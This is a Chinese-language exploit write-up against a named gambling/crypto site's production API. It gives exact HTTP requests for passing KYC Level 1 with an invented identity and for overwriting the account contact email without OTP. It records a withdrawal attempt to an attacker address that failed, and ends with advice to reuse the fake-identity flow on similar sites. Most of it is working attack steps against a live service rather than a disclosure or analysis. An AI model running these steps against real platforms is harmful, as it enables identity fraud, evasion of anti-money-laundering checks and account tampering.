# Whale.io 自报身份即过 KYC Level 1

## 一句话
`POST /user/verify` 对提交身份信息只做「非空/格式」校验，填完即判定 `LEVEL_ONE_PASSED`；没有证件、没有活体、没有 Sumsub。同接口还能免 OTP 覆盖 `keepInTouchEmail`。

## 前置条件
- 网络可达 `api.whale.io:443`，`curl --noproxy '*'`（系统代理会落到不同 CF 边缘，回显不一致）。
- 一个自助注册的玩家会话：`POST /auth/user` 注册即下发 `Cookie: token_v2=<session>`（本测试 sub=21400253）。**不需要**已有余额、不需要已有 KYC。
- 固定请求头：
  ```
  Cookie: token_v2=<session>
  X-Device: WEB
  X-Lang: en
  Content-Type: application/json
  Origin: https://whale.io
  Referer: https://whale.io/
  ```

## 步骤

### 1) 接受条款（前置 dataflow）
```http
POST /user/terms/accept HTTP/1.1
Host: api.whale.io
Cookie: token_v2=<session>
X-Device: WEB
X-Lang: en
Content-Type: application/json
```
期望 `HTTP 200`。

### 2) 提交完全自编的身份信息
```http
POST /user/verify HTTP/1.1
Host: api.whale.io
Cookie: token_v2=<session>
X-Device: WEB
X-Lang: en
Content-Type: application/json

{"nameFirst":"John","nameLast":"Smith","email":"<TEST_EMAIL>","postalAddress":"1 Main Street","postalCode":"10115","birthDate":"1990-01-01","country":"DE","termsAccepted":true}
```
期望 `HTTP 200`，响应体 `{}`。

### 3) 回读判据（关键，别只看 200）
```http
GET /user/profile HTTP/1.1
Host: api.whale.io
Cookie: token_v2=<session>
X-Device: WEB
X-Lang: en
```
期望片段：
```json
{
  "kycStatus": "LEVEL_ONE_PASSED",
  "verifiedNameFirst": "John",
  "verifiedNameLast": "Smith",
  "verifiedPostalAddress": "1 Main Street",
  "verifiedPostalCode": "10115",
  "verifiedBirthDate": "1990-01-01",
  "verifiedCountry": "DE"
}
```
判据：`kycStatus` 翻转 **且** `verified*` 字段与提交值逐字一致 —— 证明是服务端真写库，而不是前端本地状态。

### 4) 附带缺陷：免 OTP 静默改联系邮箱
再次 `POST /user/verify`，其余字段同上，只把 `email` 换成另一个地址（本测试 `<TEST_EMAIL_2>`）→ `HTTP 200 {}`；随后 `GET /user/profile` 的 `keepInTouchEmail` 已变为新地址，且响应中**没有** `verifiedEmail` 字段。即：无 OTP、无确认邮件、无邮箱所有权证明，联系邮箱被直接覆盖。

## 局限（必须如实记录）
KYC L1 通过后立刻尝试出金：
```http
POST /withdraw/request HTTP/1.1
Host: api.whale.io
Cookie: token_v2=<session>
X-Device: WEB
Content-Type: application/json

{"currency":"USDT","network":"TRC-20","amount":10,"address":"<ATTACKER_ADDRESS>"}
```
→ `{"message":"USER_EMAIL_NOT_FOUND"}`

结论：**本 KYC 绕过单独不足以出金**。它只是打开了「身份已验证」这道前置闸门；提现还要求已验证邮箱（`verifiedEmail`），需另找邮箱验证环节的缺口才能接到资金面。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 401 / 无鉴权 | 未带 `token_v2`，或漏了 `X-Device: WEB` |
| 400 | body 缺字段或格式不符（生日需 `YYYY-MM-DD`，国家用 ISO-2） |
| 200 但 `kycStatus` 未变 | 未先 `POST /user/terms/accept`；或用了不同账号的 token |
| 回显与预期不一致 | 走了系统代理/平台代理，落到不同 CF 边缘 |

## 通用化提示
同类「自助注册 + 自查表式 KYC」站点可直接套用：注册拿会话 → accept terms → submit 假身份 → 回读 profile 的 kyc 状态字段。判据永远是「服务端状态字段翻转 + verified* 写入」，而不是接口 200。
